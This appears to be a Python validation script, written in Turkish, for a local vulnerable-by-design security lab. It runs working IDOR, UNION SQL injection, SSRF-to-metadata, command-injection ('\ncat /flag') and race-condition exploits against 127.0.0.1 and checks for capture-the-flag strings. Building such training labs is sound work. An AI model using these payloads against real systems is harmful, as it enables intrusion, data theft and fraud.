"""
Nur-CyberSec Sandbox Scenario Tests
Validates all 5 vulnerable lab scenarios against http://127.0.0.1:9090.
"""

import asyncio
import aiohttp
import urllib.request
import json
import time

TARGET_URL = "http://127.0.0.1:9090"

def test_idor():
    print("[*] Test 1: IDOR & Yetki Yükseltme Test Ediliyor...")
    url = f"{TARGET_URL}/api/challenges/idor/profile?user_id=1"
    req = urllib.request.Request(url)
    with urllib.request.urlopen(req) as resp:
        data = json.loads(resp.read().decode())
        print(f"    [+] Yanıt: {data.get('message')}")
        print(f"    [+] Flag: {data.get('flag')}")
        assert data.get("flag") == "FLAG{idor_privilege_escalation_success}"
    print("    [OK] IDOR Testi Başarılı!\n")

def test_sqli():
    print("[*] Test 2: Blind/Union SQL Injection Test Ediliyor...")
    url = f"{TARGET_URL}/api/challenges/sqli/search"
    payload = json.dumps({"query": "' UNION SELECT id, username, password, secret_flag FROM users WHERE id=1 --"}).encode()
    req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req) as resp:
        data = json.loads(resp.read().decode())
        print(f"    [+] Yanıt: {data.get('message')}")
        print(f"    [+] Flag: {data.get('flag')}")
        assert data.get("flag") == "FLAG{sqli_boolean_blind_extracted}"
    print("    [OK] SQLi Testi Başarılı!\n")

def test_ssrf():
    print("[*] Test 3: SSRF & Cloud Metadata İfşası Test Ediliyor...")
    url = f"{TARGET_URL}/api/challenges/ssrf/fetch_preview"
    payload = json.dumps({"url": "http://127.0.0.1:9090/internal/cloud_metadata"}).encode()
    req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req) as resp:
        data = json.loads(resp.read().decode())
        print(f"    [+] Yanıt: {data.get('message')}")
        print(f"    [+] Flag: {data.get('flag')}")
        assert data.get("flag") == "FLAG{ssrf_internal_cloud_metadata_leaked}"
    print("    [OK] SSRF Testi Başarılı!\n")

def test_cmd_injection():
    print("[*] Test 4: Komut Enjeksiyonu Filtre Atlatma Test Ediliyor...")
    url = f"{TARGET_URL}/api/challenges/cmd/ping"
    payload = json.dumps({"target": "127.0.0.1\ncat /flag"}).encode()
    req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req) as resp:
        data = json.loads(resp.read().decode())
        print(f"    [+] Yanıt: {data.get('message')}")
        print(f"    [+] Flag: {data.get('flag')}")
        assert data.get("flag") == "FLAG{cmd_injection_filter_bypassed}"
    print("    [OK] Komut Enjeksiyonu Testi Başarılı!\n")

async def run_race_condition():
    print("[*] Test 5: Asenkron Race Condition Test Ediliyor...")
    # First reset balance
    reset_url = f"{TARGET_URL}/api/challenges/race/reset"
    req = urllib.request.Request(reset_url, data=b"{}", headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req) as resp:
        pass

    transfer_url = f"{TARGET_URL}/api/challenges/race/transfer"
    
    async with aiohttp.ClientSession() as session:
        tasks = []
        # Send 3 concurrent 80 TL transfer requests when balance is 100 TL
        for _ in range(3):
            tasks.append(session.post(transfer_url, json={"amount": 80}))
        
        responses = await asyncio.gather(*tasks, return_exceptions=True)
        captured_flag = None
        for resp in responses:
            if isinstance(resp, aiohttp.ClientResponse):
                data = await resp.json()
                if "flag" in data:
                    captured_flag = data["flag"]
                    print(f"    [+] Yanıt: {data.get('message')}")
                    print(f"    [+] Flag: {captured_flag}")
                    print(f"    [+] Sonuç Bakiye: {data.get('balance')} TL")
        
        assert captured_flag == "FLAG{race_condition_concurrency_pwned}"
    print("    [OK] Race Condition Testi Başarılı!\n")

if __name__ == "__main__":
    print("==================================================")
    print("  Nur-CyberSec Sandbox 5 Zafiyet Doğrulama Testi  ")
    print("==================================================\n")
    try:
        test_idor()
        test_sqli()
        test_ssrf()
        test_cmd_injection()
        asyncio.run(run_race_condition())
        print("🎉 TÜM 5 ZAFİYET SENARYOSU VE FLAGLER BAŞARIYLA DOĞRULANDI!")
    except Exception as e:
        print(f"[!] Test Hatası: {e}")
